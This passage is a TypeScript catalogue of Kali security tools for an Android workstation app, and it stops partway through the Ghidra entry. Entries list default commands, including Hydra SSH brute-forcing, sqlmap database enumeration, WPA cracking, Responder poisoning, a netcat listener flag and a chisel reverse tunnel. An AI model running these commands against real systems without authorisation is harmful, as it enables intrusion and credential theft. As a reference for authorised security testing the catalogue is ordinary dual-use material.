import { EnvironmentStatus, PackagePresence } from './androidEnvironment';
import { ToolboxDomain } from './workstationTools';

export type KaliCategory =
  | 'All'
  | 'Information Gathering'
  | 'Vulnerability Analysis'
  | 'Web Application Analysis'
  | 'Database Assessment'
  | 'Password Attacks'
  | 'Wireless Attacks'
  | 'Reverse Engineering'
  | 'Exploitation Tools'
  | 'Sniffing & Spoofing'
  | 'Post Exploitation'
  | 'Forensics'
  | 'System & Reporting';

export type RunnerTarget =
  | 'terminal'
  | 'nmap'
  | 'web'
  | 'crypto'
  | 'wireless'
  | 'dns'
  | 'hydra'
  | 'sniffer'
  | 'exploit'
  | 'forensics'
  | 'malware'
  | 'android'
  | 'hid'
  | 'system'
  | 'files'
  | 'settings';

export type AndroidCompatibility =
  | 'Built-in Workstation Tool'
  | 'Rootless Compatible'
  | 'Root / OTG Hardware Needed'
  | 'Android 16 Native / ADB'
  | 'CLI / Desktop Resource';

export type RootRequirement = 'No Root' | 'Optional Root' | 'Root Required';
export type RuntimeEnvironment = 'Built-in' | 'NetHunter' | 'Termux' | 'NetHunter / Termux';
export type SupportedLaunchMethod =
  | 'Interactive Workbench'
  | 'Kali / Termux Terminal'
  | 'Android Intent'
  | 'Copy Install & CLI';

export interface KaliTool {
  id: string;
  name: string;
  binary: string;
  category: Exclude<KaliCategory, 'All'>;
  toolboxDomain: ToolboxDomain | 'System';
  summary: string;
  packageName: string;
  version: string;
  defaultCommand: string;
  sampleFlags: string[];
  runner: RunnerTarget;
  pinnedByDefault?: boolean;
  androidCompatibility: AndroidCompatibility;
  rootRequirement: RootRequirement;
  installRequirement: string;
  runtimeEnv: RuntimeEnvironment;
  launchMethod: SupportedLaunchMethod;
  targetPackageId?: 'com.termux' | 'com.termux.api' | 'com.offsec.nethunter' | 'com.offsec.nethunter.kex';
  documentation: string;
}

export const KALI_CATEGORIES: KaliCategory[] = [
  'All',
  'Information Gathering',
  'Vulnerability Analysis',
  'Web Application Analysis',
  'Database Assessment',
  'Password Attacks',
  'Wireless Attacks',
  'Reverse Engineering',
  'Exploitation Tools',
  'Sniffing & Spoofing',
  'Post Exploitation',
  'Forensics',
  'System & Reporting',
];

export const TOOLBOX_DOMAINS: Array<'All' | ToolboxDomain> = [
  'All',
  'Network',
  'Web',
  'Wireless',
  'Password',
  'Forensics',
  'Malware',
  'Android',
];

export const KALI_TOOLS: KaliTool[] = [
  // NETWORK
  {
    id: 'nmap',
    name: 'Nmap Scanner',
    binary: 'nmap',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Network discovery, port scanning, OS fingerprinting, and service detection.',
    packageName: 'nmap',
    version: '7.95',
    defaultCommand: 'nmap -sT -sV -T4 192.168.1.1',
    sampleFlags: ['-sT', '-sV', '-Pn', '-p-', '-O (root)'],
    runner: 'nmap',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'Optional Root',
    installRequirement: 'pkg install nmap  |  sudo apt install nmap',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Use TCP Connect (-sT) on unrooted TECNO Android 16; SYN (-sS) and OS (-O) require root.',
  },
  {
    id: 'netcat',
    name: 'Netcat Diagnostics',
    binary: 'nc',
    category: 'Post Exploitation',
    toolboxDomain: 'Network',
    summary: 'Read and write TCP/UDP network connections, banner grabbing, and port reachability tests.',
    packageName: 'netcat-openbsd',
    version: '1.226',
    defaultCommand: 'nc -zv 192.168.1.1 22 80 443',
    sampleFlags: ['-zv', '-lvnp', '-u', '-w 3'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install netcat-openbsd  |  sudo apt install netcat-openbsd',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Works cleanly without root on ports above 1024.',
  },
  {
    id: 'dns-whois',
    name: 'DNS & WHOIS Recon',
    binary: 'dig',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Domain ownership lookup, MX/TXT/NS enumeration, and authoritative zone inspection.',
    packageName: 'dnsutils',
    version: '9.20.4',
    defaultCommand: 'dig kali.org ANY +noall +answer',
    sampleFlags: ['+short', 'ANY', 'MX', 'TXT', '@1.1.1.1'],
    runner: 'dns',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install dnsutils  |  sudo apt install dnsutils',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Fully functional on rootless Android 16 over Wi-Fi or 4G.',
  },
  {
    id: 'whois',
    name: 'Whois Lookup',
    binary: 'whois',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Query registrar records, ASN allocations, and domain registration blocks.',
    packageName: 'whois',
    version: '5.5.23',
    defaultCommand: 'whois example.org',
    sampleFlags: ['-H', '-h whois.arin.net'],
    runner: 'dns',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install whois  |  sudo apt install whois',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Standard TCP port 43 lookup; no special permissions needed.',
  },
  {
    id: 'masscan',
    name: 'Masscan Port Sweeper',
    binary: 'masscan',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Asynchronous high-rate TCP port scanner requiring raw packet access.',
    packageName: 'masscan',
    version: '1.3.2',
    defaultCommand: 'masscan 192.168.1.0/24 -p80,443 --rate=1000',
    sampleFlags: ['-p0-65535', '--rate=1000', '--banners'],
    runner: 'terminal',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install masscan (NetHunter chroot)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Requires raw socket privileges (root). On unrooted phones use Nmap -sT instead.',
  },
  {
    id: 'theharvester',
    name: 'theHarvester OSINT',
    binary: 'theHarvester',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Gather emails, subdomains, hosts, and banners from public OSINT sources.',
    packageName: 'theharvester',
    version: '4.6.0',
    defaultCommand: 'theHarvester -d kali.org -b crtsh',
    sampleFlags: ['-d', '-b crtsh', '-l 100'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install theharvester',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Pure HTTPS OSINT collector — runs smoothly inside rootless NetHunter.',
  },
  {
    id: 'amass',
    name: 'OWASP Amass',
    binary: 'amass',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'In-depth attack surface mapping and external asset discovery.',
    packageName: 'amass',
    version: '4.2.0',
    defaultCommand: 'amass enum -passive -d kali.org',
    sampleFlags: ['enum', '-passive', '-active'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install amass',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Prefer -passive mode on mobile connections to stay within memory limits.',
  },
  {
    id: 'sherlock',
    name: 'Sherlock Username Recon',
    binary: 'sherlock',
    category: 'Information Gathering',
    toolboxDomain: 'Network',
    summary: 'Hunt down social media accounts by username across public networks.',
    packageName: 'sherlock',
    version: '0.15.0',
    defaultCommand: 'sherlock kali_researcher',
    sampleFlags: ['--timeout 5', '--print-found'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pipx install sherlock-project  |  sudo apt install sherlock',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Python OSINT CLI; works inside both Termux and rootless NetHunter.',
  },
  {
    id: 'tshark',
    name: 'Packet Sniffer (TShark)',
    binary: 'tshark',
    category: 'Sniffing & Spoofing',
    toolboxDomain: 'Network',
    summary: 'Protocol analyzer for inspecting captured PCAP traces and TCP, DNS, HTTP, and TLS frames.',
    packageName: 'tshark',
    version: '4.4.3',
    defaultCommand: 'tshark -r capture.pcap -Y http',
    sampleFlags: ['-r capture.pcap', '-Y http', '-i wlan0 (root)'],
    runner: 'sniffer',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'Optional Root',
    installRequirement: 'pkg install tshark  |  sudo apt install tshark',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Offline PCAP reading (-r) needs no root; live interface capture (-i wlan0) requires root.',
  },
  {
    id: 'lynis',
    name: 'Lynis Security Audit',
    binary: 'lynis',
    category: 'Vulnerability Analysis',
    toolboxDomain: 'Network',
    summary: 'Host-based Unix/Linux security auditing, hardening checks, and compliance scoring.',
    packageName: 'lynis',
    version: '3.1.1',
    defaultCommand: 'lynis audit system --quick',
    sampleFlags: ['audit system', '--quick', '--pentest'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'Optional Root',
    installRequirement: 'sudo apt install lynis',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Audits local chroot configuration; privileged checks require root.',
  },
  {
    id: 'proxychains',
    name: 'ProxyChains4',
    binary: 'proxychains4',
    category: 'Post Exploitation',
    toolboxDomain: 'Network',
    summary: 'Route TCP traffic through Tor or SSH dynamic SOCKS tunnels.',
    packageName: 'proxychains4',
    version: '4.17',
    defaultCommand: 'proxychains4 nmap -sT -Pn 10.10.10.5',
    sampleFlags: ['-q', '-f /etc/proxychains4.conf'],
    runner: 'system',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install proxychains-ng  |  sudo apt install proxychains4',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Routes user-space TCP connect calls through Tor/SOCKS5.',
  },
  {
    id: 'chisel',
    name: 'Chisel Tunnel',
    binary: 'chisel',
    category: 'Post Exploitation',
    toolboxDomain: 'Network',
    summary: 'Fast TCP/UDP tunnel transported over HTTP and secured via SSH.',
    packageName: 'chisel',
    version: '1.10.1',
    defaultCommand: 'chisel client https://lab.example:8000 R:socks',
    sampleFlags: ['server', 'client', 'R:socks'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install chisel',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'ARM64 Go binary works natively inside Termux and NetHunter.',
  },

  // WEB
  {
    id: 'burpsuite',
    name: 'Burp Proxy Workflows',
    binary: 'burpsuite',
    category: 'Web Application Analysis',
    toolboxDomain: 'Web',
    summary: 'Intercepting HTTP proxy workflows, repeater guides, and Android proxy certificate setup.',
    packageName: 'burpsuite',
    version: '2025.2',
    defaultCommand: 'burpsuite --diagnostics',
    sampleFlags: ['--project-file', '--config-file'],
    runner: 'web',
    androidCompatibility: 'CLI / Desktop Resource',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install burpsuite (Run inside KeX Desktop)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Requires Java GUI via NetHunter KeX desktop or proxying TECNO Wi-Fi to a desktop Burp listener.',
  },
  {
    id: 'owasp-zap',
    name: 'OWASP ZAP Resources',
    binary: 'zaproxy',
    category: 'Web Application Analysis',
    toolboxDomain: 'Web',
    summary: 'Open-source web proxy, baseline headless scanner, and automated passive/active spidering.',
    packageName: 'zaproxy',
    version: '2.16.0',
    defaultCommand: 'zaproxy -cmd -quickurl http://127.0.0.1:3000',
    sampleFlags: ['-cmd', '-quickurl', '-daemon'],
    runner: 'web',
    androidCompatibility: 'CLI / Desktop Resource',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install zaproxy (Requires KeX or headless -cmd)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Use -cmd or -daemon headless flags on 8GB RAM smartphones to reduce overhead.',
  },
  {
    id: 'ffuf',
    name: 'FFuf Web Fuzzer',
    binary: 'ffuf',
    category: 'Web Application Analysis',
    toolboxDomain: 'Web',
    summary: 'Fast Go-based web fuzzer for parameter discovery, vhosts, and endpoint enumeration.',
    packageName: 'ffuf',
    version: '2.1.0',
    defaultCommand: 'ffuf -u http://192.168.1.10/FUZZ -w /usr/share/wordlists/common.txt',
    sampleFlags: ['-mc 200,301', '-fs 0', '-t 40'],
    runner: 'web',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install ffuf  |  sudo apt install ffuf',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Fastest directory fuzzer on ARM64 Android phones without root.',
  },
  {
    id: 'gobuster',
    name: 'Gobuster DirProbe',
    binary: 'gobuster',
    category: 'Web Application Analysis',
    toolboxDomain: 'Web',
    summary: 'High-speed URI directory, DNS subdomain, and virtual host brute-forcer.',
    packageName: 'gobuster',
    version: '3.6.0',
    defaultCommand: 'gobuster dir -u http://192.168.1.10 -w /usr/share/wordlists/common.txt',
    sampleFlags: ['dir', 'dns', 'vhost', '-t 30', '-x php,txt'],
    runner: 'web',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install gobuster  |  sudo apt install gobuster',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Ideal for rootless web endpoint discovery.',
  },
  {
    id: 'sqlmap',
    name: 'SQLmap Probe',
    binary: 'sqlmap',
    category: 'Database Assessment',
    toolboxDomain: 'Web',
    summary: 'Automated SQL injection detection and database schema fingerprinting.',
    packageName: 'sqlmap',
    version: '1.9.2',
    defaultCommand: 'sqlmap -u "http://target.local/item?id=1" --batch --dbs',
    sampleFlags: ['--batch', '--dbs', '--tables', '--level=1'],
    runner: 'web',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install python && pip install sqlmap  |  sudo apt install sqlmap',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Pure Python — runs identically in Termux and NetHunter without root.',
  },
  {
    id: 'nikto',
    name: 'Nikto Web Scanner',
    binary: 'nikto',
    category: 'Vulnerability Analysis',
    toolboxDomain: 'Web',
    summary: 'HTTP server misconfiguration, dangerous CGI, and outdated header scanner.',
    packageName: 'nikto',
    version: '2.5.0',
    defaultCommand: 'nikto -h http://192.168.1.10',
    sampleFlags: ['-h', '-ssl', '-Tuning 123', '-o report.txt'],
    runner: 'web',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install perl && sudo apt install nikto',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Perl web server scanner for authorized targets.',
  },
  {
    id: 'wpscan',
    name: 'WPScan Auditor',
    binary: 'wpscan',
    category: 'Web Application Analysis',
    toolboxDomain: 'Web',
    summary: 'WordPress core, plugin, theme vulnerability, and user enumeration.',
    packageName: 'wpscan',
    version: '3.8.27',
    defaultCommand: 'wpscan --url https://target.local --enumerate vp',
    sampleFlags: ['--enumerate vp', '--enumerate u', '--random-user-agent'],
    runner: 'web',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install wpscan',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Ruby-based scanner; runs cleanly inside NetHunter rootless chroot.',
  },

  // WIRELESS
  {
    id: 'aircrack',
    name: 'Aircrack-ng Suite',
    binary: 'aircrack-ng',
    category: 'Wireless Attacks',
    toolboxDomain: 'Wireless',
    summary: '802.11 capture auditing, monitor mode checks, and WPA handshake verification.',
    packageName: 'aircrack-ng',
    version: '1.7',
    defaultCommand: 'aircrack-ng -w /usr/share/wordlists/rockyou-top50.txt capture.cap',
    sampleFlags: ['-w', '-b', 'airmon-ng (root)'],
    runner: 'wireless',
    pinnedByDefault: true,
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Optional Root',
    installRequirement: 'pkg install root-repo && pkg install aircrack-ng  |  sudo apt install aircrack-ng',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Offline .cap cracking works without root; live monitor/injection requires root + OTG Wi-Fi adapter.',
  },
  {
    id: 'wifite',
    name: 'Wifite2 Wireless',
    binary: 'wifite',
    category: 'Wireless Attacks',
    toolboxDomain: 'Wireless',
    summary: 'Automated wireless auditing wrapper requiring monitor-capable USB OTG WLAN.',
    packageName: 'wifite',
    version: '2.7.0',
    defaultCommand: 'wifite --kill --dict /usr/share/wordlists/rockyou-top50.txt',
    sampleFlags: ['--kill', '--pmkid', '-c 6'],
    runner: 'wireless',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install wifite (Requires root + OTG monitor adapter)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Unavailable on unrooted stock TECNO Android 16 internal chipset; requires root + supported external adapter.',
  },
  {
    id: 'kismet',
    name: 'Kismet RF Monitor',
    binary: 'kismet',
    category: 'Wireless Attacks',
    toolboxDomain: 'Wireless',
    summary: 'Passive 802.11, Bluetooth, and SDR wireless detector and sniffer.',
    packageName: 'kismet',
    version: '2024.09',
    defaultCommand: 'kismet -c wlan0mon',
    sampleFlags: ['-c wlan0mon', '--no-ncurses'],
    runner: 'wireless',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install kismet',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Requires external USB Wi-Fi/RTL-SDR OTG hardware or rooted NetHunter kernel.',
  },
  {
    id: 'macchanger',
    name: 'MAC Changer',
    binary: 'macchanger',
    category: 'Sniffing & Spoofing',
    toolboxDomain: 'Wireless',
    summary: 'Inspect and randomize wireless or USB OTG interface hardware MAC addresses.',
    packageName: 'macchanger',
    version: '1.7.0',
    defaultCommand: 'macchanger -s wlan0',
    sampleFlags: ['-s wlan0', '-r wlan0 (root)'],
    runner: 'wireless',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install macchanger',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Android 10–16 already randomizes Wi-Fi MAC per SSID natively; manual overriding needs root.',
  },
  {
    id: 'bettercap',
    name: 'Bettercap Recon',
    binary: 'bettercap',
    category: 'Sniffing & Spoofing',
    toolboxDomain: 'Wireless',
    summary: 'Wi-Fi, BLE, and IPv4/IPv6 network reconnaissance framework.',
    packageName: 'bettercap',
    version: '2.33.0',
    defaultCommand: 'bettercap -iface wlan0',
    sampleFlags: ['-iface wlan0', '-eval "net.probe on"'],
    runner: 'sniffer',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install bettercap',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Live packet manipulation requires root capabilities.',
  },
  {
    id: 'responder',
    name: 'Responder LLMNR',
    binary: 'responder',
    category: 'Sniffing & Spoofing',
    toolboxDomain: 'Wireless',
    summary: 'LLMNR, NBT-NS, and MDNS passive analyzer for local subnet audits.',
    packageName: 'responder',
    version: '3.1.4',
    defaultCommand: 'responder -I wlan0 -A',
    sampleFlags: ['-I wlan0', '-A'],
    runner: 'terminal',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'sudo apt install responder',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Requires privileged UDP/TCP ports (<1024) on Android.',
  },
  {
    id: 'nethunter-hid',
    name: 'USB HID / BadUSB Lab',
    binary: 'ducky',
    category: 'Wireless Attacks',
    toolboxDomain: 'Wireless',
    summary: 'NetHunter USB OTG keyboard payload editor and DuckyScript syntax validator.',
    packageName: 'nethunter-hid',
    version: '2026.2',
    defaultCommand: 'open hid',
    sampleFlags: ['--validate', '--usb-otg'],
    runner: 'hid',
    androidCompatibility: 'Root / OTG Hardware Needed',
    rootRequirement: 'Root Required',
    installRequirement: 'NetHunter App + Kernel USB ConfigFS Gadget Support',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Script validation runs in browser; physical USB HID emulation requires NetHunter kernel USB gadget.',
  },

  // PASSWORD
  {
    id: 'john',
    name: 'John the Ripper',
    binary: 'john',
    category: 'Password Attacks',
    toolboxDomain: 'Password',
    summary: 'Offline password hash auditor supporting salted SHA, bcrypt, and ZIP hashes.',
    packageName: 'john',
    version: '1.9.0-jumbo',
    defaultCommand: 'john --wordlist=/usr/share/wordlists/rockyou-top50.txt hashes.txt',
    sampleFlags: ['--wordlist=', '--format=Raw-SHA256', '--show'],
    runner: 'crypto',
    pinnedByDefault: true,
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install john  |  sudo apt install john',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'CPU-based ARM64 builds compile and run cleanly in Termux & NetHunter without root.',
  },
  {
    id: 'hashcat',
    name: 'Hashcat Compatibility',
    binary: 'hashcat',
    category: 'Password Attacks',
    toolboxDomain: 'Password',
    summary: 'GPU/CPU rule-based password recovery (limited on mobile GPUs — CPU/desktop offload recommended).',
    packageName: 'hashcat',
    version: '6.2.6',
    defaultCommand: 'hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou-top50.txt --force',
    sampleFlags: ['-m 0', '-m 1400', '-a 0', '--force'],
    runner: 'crypto',
    androidCompatibility: 'CLI / Desktop Resource',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install hashcat (CPU fallback only on Android)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Android Mali/MediaTek GPUs lack desktop OpenCL ICDs; use John the Ripper on phone or offload Hashcat to PC.',
  },
  {
    id: 'hashid',
    name: 'Hash & Entropy Auditor',
    binary: 'hashid',
    category: 'Password Attacks',
    toolboxDomain: 'Password',
    summary: 'Identify unknown hash formats, compute WebCrypto digests, encode/decode, and audit password strength.',
    packageName: 'hashid',
    version: '3.1.4',
    defaultCommand: 'hashid 5d41402abc4b2a76b9719d911017c592',
    sampleFlags: ['-m', '-j', '-e'],
    runner: 'crypto',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in (WebCrypto + local TS analyzer; optional: sudo apt install hashid)',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Runs 100% locally offline inside Kali Spark with WebCrypto SHA-1/256/512.',
  },
  {
    id: 'hydra',
    name: 'THC Hydra',
    binary: 'hydra',
    category: 'Password Attacks',
    toolboxDomain: 'Password',
    summary: 'Parallelized network login auditor for SSH, FTP, HTTP, SMB, and RDP.',
    packageName: 'hydra',
    version: '9.5',
    defaultCommand: 'hydra -l admin -P /usr/share/wordlists/rockyou-top50.txt ssh://192.168.1.25',
    sampleFlags: ['-l', '-P', '-t 4', '-V', '-f'],
    runner: 'hydra',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install hydra  |  sudo apt install hydra',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Standard TCP authentication auditor; works natively in Termux without root.',
  },
  {
    id: 'crunch',
    name: 'Crunch Wordlist Gen',
    binary: 'crunch',
    category: 'Password Attacks',
    toolboxDomain: 'Password',
    summary: 'Generate custom pattern-based dictionaries for authorized password audits.',
    packageName: 'crunch',
    version: '3.6',
    defaultCommand: 'crunch 6 8 0123456789 -o ~/loot/pins.txt',
    sampleFlags: ['-t', '-o', '-b'],
    runner: 'terminal',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install crunch  |  sudo apt install crunch',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Watch free phone storage when generating large wordlists.',
  },

  // FORENSICS
  {
    id: 'autopsy',
    name: 'Autopsy & Sleuth Kit',
    binary: 'fls',
    category: 'Forensics',
    toolboxDomain: 'Forensics',
    summary: 'Disk image timeline analysis, deleted file recovery, and Sleuth Kit artifact triage.',
    packageName: 'sleuthkit',
    version: '4.12.1',
    defaultCommand: 'fls -r -p image.dd',
    sampleFlags: ['-r', '-p', '-d', 'mmls'],
    runner: 'forensics',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install sleuthkit (Autopsy GUI requires desktop/KeX)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Sleuth Kit CLI tools (fls, mmls, icat) run smoothly in NetHunter; Autopsy Java GUI is best on desktop.',
  },
  {
    id: 'binwalk',
    name: 'Forensics & Hex Lab',
    binary: 'binwalk',
    category: 'Forensics',
    toolboxDomain: 'Forensics',
    summary: 'Inspect hex dumps, extract ASCII strings, detect magic signatures, and compute file hashes.',
    packageName: 'binwalk',
    version: '2.3.4',
    defaultCommand: 'binwalk -e firmware.bin',
    sampleFlags: ['-e', '-B', '-E', '-M'],
    runner: 'forensics',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in Hex/Strings/Hash Lab + sudo apt install binwalk',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Built-in hex dump, ASCII string extraction, and file hashing run locally.',
  },
  {
    id: 'exiftool',
    name: 'ExifTool Metadata',
    binary: 'exiftool',
    category: 'Forensics',
    toolboxDomain: 'Forensics',
    summary: 'Read, inspect, and strip EXIF, GPS, and XMP metadata from media and documents.',
    packageName: 'libimage-exiftool-perl',
    version: '13.00',
    defaultCommand: 'exiftool ~/notes.txt',
    sampleFlags: ['-all=', '-gps:all', '-j'],
    runner: 'forensics',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install exiftool  |  sudo apt install libimage-exiftool-perl',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Great for stripping location tags from photos directly inside Termux.',
  },

  // MALWARE
  {
    id: 'yara',
    name: 'YARA Rule Scanner',
    binary: 'yara',
    category: 'Forensics',
    toolboxDomain: 'Malware',
    summary: 'Pattern-matching malware triage engine for inspecting APKs, ELF binaries, and scripts.',
    packageName: 'yara',
    version: '4.5.2',
    defaultCommand: 'yara -r rules.yar ~/loot/',
    sampleFlags: ['-r', '-s', '-w'],
    runner: 'malware',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in Static YARA Lab + pkg install yara  |  sudo apt install yara',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Includes built-in Android/Smali YARA indicator scanner; CLI yara runs rootless in Termux/NetHunter.',
  },
  {
    id: 'clamav',
    name: 'ClamAV Static Scanner',
    binary: 'clamscan',
    category: 'Vulnerability Analysis',
    toolboxDomain: 'Malware',
    summary: 'Signature-based open-source malware scanner for downloads, archives, and APKs.',
    packageName: 'clamav',
    version: '1.4.1',
    defaultCommand: 'clamscan -r --infected ~/loot/',
    sampleFlags: ['-r', '--infected', 'freshclam'],
    runner: 'malware',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install clamav  |  sudo apt install clamav',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Note: freshclam signature databases use ~400MB storage; run `freshclam` before first scan.',
  },
  {
    id: 'jadx',
    name: 'JADX APK Decompiler',
    binary: 'jadx',
    category: 'Reverse Engineering',
    toolboxDomain: 'Malware',
    summary: 'Decompile Android DEX/APK bytecode into readable Java source for static malware analysis.',
    packageName: 'jadx',
    version: '1.5.1',
    defaultCommand: 'jadx -d ~/loot/jadx_out sample.apk',
    sampleFlags: ['-d', '--deobf', '--no-res'],
    runner: 'malware',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install openjdk-17 && sudo apt install jadx',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Use jadx CLI (`jadx -d out app.apk`) on phone; GUI requires KeX desktop.',
  },
  {
    id: 'radare2',
    name: 'Radare2 Disassembler',
    binary: 'r2',
    category: 'Reverse Engineering',
    toolboxDomain: 'Malware',
    summary: 'ARM64/x86 binary analysis, hex inspection, and ELF/APK disassembly framework.',
    packageName: 'radare2',
    version: '5.9.8',
    defaultCommand: 'r2 -A /home/kali/scripts/recon.sh',
    sampleFlags: ['-A', '-w', '-q -c afl'],
    runner: 'forensics',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install radare2  |  sudo apt install radare2',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Runs natively on ARM64 without root.',
  },
  {
    id: 'ghidra',
    name: 'Ghidra Headless',
    binary: 'ghidra',
    category: 'Reverse Engineering',
    toolboxDomain: 'Malware',
